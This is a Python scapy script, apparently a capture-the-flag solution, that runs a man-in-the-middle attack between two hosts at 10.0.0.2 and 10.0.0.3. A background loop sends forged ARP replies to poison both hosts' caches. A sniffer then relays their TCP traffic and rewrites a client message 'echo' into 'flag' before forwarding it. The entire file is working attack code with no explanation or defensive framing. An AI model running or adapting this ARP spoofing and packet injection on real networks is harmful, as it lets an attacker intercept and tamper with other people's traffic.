import threading
import time

from scapy.layers.inet import IP, TCP
from scapy.layers.l2 import ARP, Ether, get_if_hwaddr
from scapy.packet import Raw
from scapy.sendrecv import sendp, sniff, sr1

IFACE = "eth0"
CLIENT_IP = "10.0.0.2"
SERVER_IP = "10.0.0.3"
MY_MAC = get_if_hwaddr(IFACE)

# Resolve MACs once upfront instead of on every packet
reply_server = sr1(ARP(pdst=SERVER_IP), iface=IFACE, timeout=2, verbose=False)
reply_client = sr1(ARP(pdst=CLIENT_IP), iface=IFACE, timeout=2, verbose=False)

SERVER_MAC = reply_server[ARP].hwsrc if reply_server else None
CLIENT_MAC = reply_client[ARP].hwsrc if reply_client else None


def arp_spoof_loop(interval=1.0):
    if not SERVER_MAC or not CLIENT_MAC:
        return
    pkt_to_server = Ether(dst=SERVER_MAC, src=MY_MAC) / ARP(
        op=2, psrc=CLIENT_IP, hwsrc=MY_MAC, pdst=SERVER_IP, hwdst=SERVER_MAC
    )
    pkt_to_client = Ether(dst=CLIENT_MAC, src=MY_MAC) / ARP(
        op=2, psrc=SERVER_IP, hwsrc=MY_MAC, pdst=CLIENT_IP, hwdst=CLIENT_MAC
    )
    while True:
        sendp([pkt_to_server, pkt_to_client], iface=IFACE, verbose=False)
        time.sleep(interval)


threading.Thread(target=arp_spoof_loop, daemon=True).start()


def handle_client_packet(pkt):
    if pkt.haslayer(TCP) and pkt.haslayer(IP):
        pkt_iface = getattr(pkt, "sniffed_on", None)
        src_mac = pkt[Ether].src
        dst_mac = pkt[Ether].dst
        src_ip = pkt[IP].src
        dst_ip = pkt[IP].dst
        sport = pkt[TCP].sport
        dport = pkt[TCP].dport
        flags = pkt[TCP].flags
        seq = pkt[TCP].seq
        ack = pkt[TCP].ack
        payload = pkt[Raw].load if pkt.haslayer(Raw) else b""
        print(
            f"iface: {pkt_iface} | {src_mac} {src_ip}:{sport} -> {dst_mac} {dst_ip}:{dport} seq={seq} ack={ack} [Flags: {flags}] payload: {payload}"
        )
        if src_mac != MY_MAC and MY_MAC == pkt[Ether].dst:
            if src_ip == "10.0.0.3":
                sendp(
                    Ether(src=MY_MAC, dst=CLIENT_MAC)
                    / IP(src="10.0.0.3", dst="10.0.0.2")
                    / TCP(
                        sport=sport,
                        dport=dport,
                        seq=seq,
                        ack=ack,
                        flags=flags,
                    )
                    / Raw(load=payload),
                    iface=IFACE,
                )
            if src_ip == "10.0.0.2":
                if dst_ip == "10.0.0.3" and payload == b"echo":
                    print("replacing echo with flag")
                    sendp(
                        Ether(src=MY_MAC, dst=SERVER_MAC)
                        / IP(src="10.0.0.2", dst="10.0.0.3")
                        / TCP(
                            sport=sport,
                            dport=dport,
                            seq=seq,
                            ack=ack,
                            flags="PA",
                        )
                        / Raw(load=b"flag"),
                        iface=IFACE,
                    )
                else:
                    sendp(
                        Ether(src=MY_MAC, dst=SERVER_MAC)
                        / IP(src="10.0.0.2", dst="10.0.0.3")
                        / TCP(
                            sport=sport,
                            dport=dport,
                            seq=seq,
                            ack=ack,
                            flags=flags,
                        )
                        / Raw(load=payload),
                        iface=IFACE,
                    )


sniff(filter="tcp", prn=handle_client_packet, store=0, iface=IFACE)
